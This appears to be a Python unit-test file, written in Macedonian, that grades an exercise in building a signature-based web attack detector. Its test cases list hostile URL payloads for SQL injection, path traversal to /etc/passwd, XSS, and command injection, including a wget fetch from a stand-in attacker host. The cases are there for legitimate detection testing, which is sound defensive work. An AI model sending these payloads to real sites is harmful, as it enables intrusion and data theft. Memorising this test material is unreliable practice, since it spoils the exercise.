"""Ниво 1 (А):  python -m unittest test_nivo1 -v"""
import re
import unittest

import potpisi

OZNAKI = {"SQLI-OR", "SQLI-UNION", "TRAV", "XSS", "CMD"}

NORMALNI = [
    "/index.html", "/styles.css", "/product?id=5&category=2", "/profile?name=ana&id=7",
    "/search?q=trade+union+history", "/search?q=select+a+union+member", "/search?q=script+writing",
    "/search?q=javascript+course", "/search?q=cat+food", "/search?q=or+1+is+enough", "/search?q=tom;catalogue",
    "/books?author=O%27Reilly", "/help?q=what%20is%201%3D1", "/page?onload=true&p=3",
    "/list?x=1&id=5&ls=2", "/download?file=report.v2..final.pdf", "/ping?host=8.8.8.8",
]


class Nivo1(unittest.TestCase):
    def proveri_potpis(self, oznaka, pateki):
        for p in pateki:
            self.assertIn(oznaka, potpisi.otkrij(p), f"{oznaka} треба да алармира за: {p}")

    def test_01_raskodiranje(self):
        self.assertEqual(potpisi.normaliziraj("/a?q=1+2%202%27"), "/a?q=1 2 2'")

    def test_02_dvojno_i_trojno_kodiranje(self):
        self.assertEqual(potpisi.normaliziraj("%252e%252e%252f"), "../")
        self.assertEqual(potpisi.normaliziraj("%25253cscript"), "<script")

    def test_03_komentari_prazni_mesta_mali_bukvi(self):
        self.assertEqual(potpisi.normaliziraj("UNION/**/SeLeCt"), "union select")
        self.assertEqual(potpisi.normaliziraj("a%09%0a  b/* komentar\n so dva reda */c"), "a b c")
        self.assertEqual(potpisi.normaliziraj("1%2F%2A%2A%2For"), "1 or", "прво раскодирајте, па вадете коментари")

    def test_04_pet_potpisi(self):
        self.assertEqual(set(potpisi.POTPISI), OZNAKI)
        self.assertTrue(all(isinstance(v, re.Pattern) for v in potpisi.POTPISI.values()), "вредностите се re.compile(...)")

    def test_05_sqli_or(self):
        self.proveri_potpis("SQLI-OR", [
            "/login?u=admin'+or+'1'='1", "/login?u=x%27%20OR%201%3D1%20--", "/login?u=a%22+or+%22a%22=%22a",
            "/login?u=admin')+or+('1'='1", "/login?u=x'/**/Or/**/2=2",
        ])

    def test_06_sqli_union(self):
        self.proveri_potpis("SQLI-UNION", [
            "/item?id=1+union+select+korisnik+from+korisnici", "/item?id=-1%20UNION%20ALL%20SELECT%20null",
            "/item?id=7/**/UnIoN/**/sElEcT/**/1,2", "/item?id=1%2509union%250aselect%25201",
        ])

    def test_07_izleguvanje_od_papka(self):
        self.proveri_potpis("TRAV", [
            "/download?file=../../etc/passwd", "/download?file=..%2f..%2fetc%2fpasswd",
            "/download?file=%252e%252e%252fetc", "/download?file=..%5c..%5cwindows%5cwin.ini",
        ])

    def test_08_xss(self):
        self.proveri_potpis("XSS", [
            "/c?t=<script>alert(1)</script>", "/c?t=%3CScRiPt%3Ealert(1)", "/c?t=<img+src=x+onerror=alert(1)>",
            "/c?t=<svg%0aonload=alert(1)>", "/c?t=<a%20href=JavaScript:alert(1)>",
        ])

    def test_09_komandi(self):
        self.proveri_potpis("CMD", [
            "/ping?host=8.8.8.8;cat+/etc/passwd", "/ping?host=localhost|whoami", "/ping?host=127.0.0.1%26%26id",
            "/ping?host=x%3Bwget%20http://napad.example/s.sh", "/ping?host=y%7C+ls+-la",
        ])

    def test_10_nema_lazni_alarmi(self):
        for p in NORMALNI:
            self.assertEqual(potpisi.otkrij(p), set(), f"лажен аларм за нормално барање: {p}")


if __name__ == "__main__":
    unittest.main()
